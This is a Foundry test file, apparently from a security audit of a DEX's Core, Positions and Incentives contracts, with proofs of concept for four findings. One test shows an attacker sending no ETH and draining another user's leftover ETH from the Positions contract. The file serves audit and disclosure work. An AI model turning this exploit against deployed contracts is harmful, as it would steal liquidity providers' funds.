// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.8.30;

// Prover 1: B-S07 (Incentives refund), B-S10 (dirty swap calldata), A-S11 (CoreLib.swap memory), E-S02 (periphery ETH).

import {Test} from "forge-std/Test.sol";
import {Core} from "../../../src/Core.sol";
import {ICore} from "../../../src/interfaces/ICore.sol";
import {IIncentives} from "../../../src/interfaces/IIncentives.sol";
import {Incentives} from "../../../src/Incentives.sol";
import {Positions} from "../../../src/Positions.sol";
import {CoreLib} from "../../../src/libraries/CoreLib.sol";
import {DropKey} from "../../../src/types/dropKey.sol";
import {ClaimKey} from "../../../src/types/claimKey.sol";
import {PoolKey} from "../../../src/types/poolKey.sol";
import {PoolState} from "../../../src/types/poolState.sol";
import {PoolBalanceUpdate} from "../../../src/types/poolBalanceUpdate.sol";
import {createConcentratedPoolConfig} from "../../../src/types/poolConfig.sol";
import {SwapParameters, createSwapParameters} from "../../../src/types/swapParameters.sol";
import {MIN_SQRT_RATIO} from "../../../src/types/sqrtRatio.sol";
import {NATIVE_TOKEN_ADDRESS} from "../../../src/math/constants.sol";
import {AToken} from "../A/ABase.sol";

/// Ordinary (unprivileged) locker: anyone can deploy this and call Core.lock().
contract P1Locker {
    using CoreLib for ICore;

    ICore immutable core;
    bytes payload;
    PoolKey key;
    uint256 mode; // 0 raw call, 1 CoreLib.swap + memory check
    PoolState public lastState;
    bool public memoryOk;

    constructor(ICore c) {
        core = c;
    }

    function rawSwap(bytes calldata p) external {
        payload = p;
        mode = 0;
        _lock();
    }

    function libSwap(PoolKey calldata k) external {
        key = k;
        mode = 1;
        _lock();
    }

    function _lock() internal {
        (bool ok, bytes memory ret) = address(core).call(abi.encodeWithSelector(bytes4(0xf83d08ba)));
        if (!ok) assembly { revert(add(ret, 32), mload(ret)) }
    }

    function locked_6416899205(uint256) external {
        require(msg.sender == address(core));
        if (mode == 0) {
            (bool ok, bytes memory ret) = address(core).call(payload);
            if (!ok) assembly { revert(add(ret, 32), mload(ret)) }
        } else {
            PoolKey memory k = key;
            uint256 fmpBefore;
            assembly { fmpBefore := mload(0x40) }
            (, PoolState s) = core.swap(0, k, createSwapParameters(MIN_SQRT_RATIO, 0, false, 0));
            uint256[] memory fresh = new uint256[](4);
            bytes memory enc = abi.encode(uint256(1), uint256(2));
            uint256 fmpAfter;
            assembly { fmpAfter := mload(0x40) }
            memoryOk = fresh[0] == 0 && fresh[3] == 0 && enc.length == 64 && fmpAfter > fmpBefore
                && k.token0 == key.token0 && k.token1 == key.token1;
            lastState = s;
        }
    }
}

contract P1MiscTest is Test {
    using CoreLib for ICore;

    Core core;
    Positions positions;
    AToken tA;
    AToken tB;
    address lp = makeAddr("lp");
    address attacker = makeAddr("attacker");
    uint64 constant FEE_03 = 55340232221128654;

    function setUp() public {
        core = new Core();
        positions = new Positions(core, address(this), 0, 0);
        tA = new AToken();
        tB = new AToken();
        if (address(tA) > address(tB)) (tA, tB) = (tB, tA);
    }

    // B-S07: the drop owner can refund at any time; a holder of a valid proof then cannot claim.
    function test_BS07_ownerRefundBlocksPendingClaim() public {
        Incentives inc = new Incentives();
        address dropOwner = makeAddr("dropOwner");
        address claimant = makeAddr("claimant");
        ClaimKey memory c = ClaimKey({index: 0, account: claimant, amount: 100e18});
        DropKey memory dk = DropKey({owner: dropOwner, token: address(tA), root: c.toClaimId()});
        tA.mint(dropOwner, 100e18);
        vm.startPrank(dropOwner);
        tA.approve(address(inc), type(uint256).max);
        inc.fund(dk, 100e18);
        inc.refund(dk); // front-runs the claim
        vm.stopPrank();
        vm.expectRevert(IIncentives.InsufficientFunds.selector);
        inc.claim(dk, c, new bytes32[](0));
        assertEq(tA.balanceOf(dropOwner), 100e18);
        assertEq(tA.balanceOf(claimant), 0);
    }

    function _plainPool() internal returns (PoolKey memory key) {
        key = PoolKey({token0: address(tA), token1: address(tB), config: createConcentratedPoolConfig(FEE_03, 100, address(0))});
        positions.maybeInitializePool(key, 0);
    }

    // B-S10: dirty upper bits in token0 change the pool id; the swap reverts PoolNotInitialized (no wrong pool used).
    function test_BS10_dirtySwapCalldataReverts() public {
        PoolKey memory key = _plainPool();
        P1Locker l = new P1Locker(core);
        SwapParameters p = createSwapParameters(MIN_SQRT_RATIO, 0, false, 0);
        bytes memory clean = abi.encodePacked(bytes4(0), bytes32(uint256(uint160(key.token0))), bytes32(uint256(uint160(key.token1))), key.config, p);
        l.rawSwap(clean); // clean no-op swap succeeds
        bytes memory dirty = abi.encodePacked(bytes4(0), bytes32(uint256(uint160(key.token0)) | (uint256(1) << 200)), bytes32(uint256(uint160(key.token1))), key.config, p);
        vm.expectRevert(bytes4(0x486aa307)); // PoolNotInitialized()
        l.rawSwap(dirty);
    }

    // A-S11: CoreLib.swap writes calldata at the free pointer without bumping it; later allocations still behave.
    function test_AS11_coreLibSwapMemoryUse() public {
        PoolKey memory key = _plainPool();
        P1Locker l = new P1Locker(core);
        l.libSwap(key);
        assertTrue(l.memoryOk(), "no memory corruption observed");
        assertEq(PoolState.unwrap(l.lastState()), PoolState.unwrap(ICore(payable(address(core))).poolState(key.toPoolId())));
    }

    // E-S02: a caller with msg.value 0 deposits native token paid from ETH another user left in Positions.
    function test_ES02_zeroValueCallerSpendsLeftoverEth() public {
        PoolKey memory key = PoolKey({token0: NATIVE_TOKEN_ADDRESS, token1: address(tB), config: createConcentratedPoolConfig(FEE_03, 100, address(0))});
        positions.maybeInitializePool(key, 0);
        tB.mint(lp, 1 ether);
        vm.prank(lp);
        tB.approve(address(positions), type(uint256).max);
        vm.deal(lp, 10 ether);
        vm.prank(lp);
        positions.mintAndDeposit{value: 10 ether}(key, -1000, 1000, 10 ether, 1 ether, 0); // ~9 ETH left over
        uint256 left = address(positions).balance;
        assertGt(left, 8 ether);

        assertEq(attacker.balance, 0);
        vm.startPrank(attacker);
        // range above the current price: only token0 (ETH) is needed; attacker sends no ETH
        (uint256 id, uint128 liq, uint128 a0,) = positions.mintAndDeposit(key, 1000, 2000, uint128(left), 0, 0);
        positions.withdraw(id, key, 1000, 2000, liq);
        vm.stopPrank();
        emit log_named_uint("ETH paid from Positions balance", a0);
        emit log_named_uint("attacker ETH after withdraw", attacker.balance);
        assertGt(attacker.balance, 8 ether, "attacker withdrew the LP's leftover ETH without sending any");
    }
}
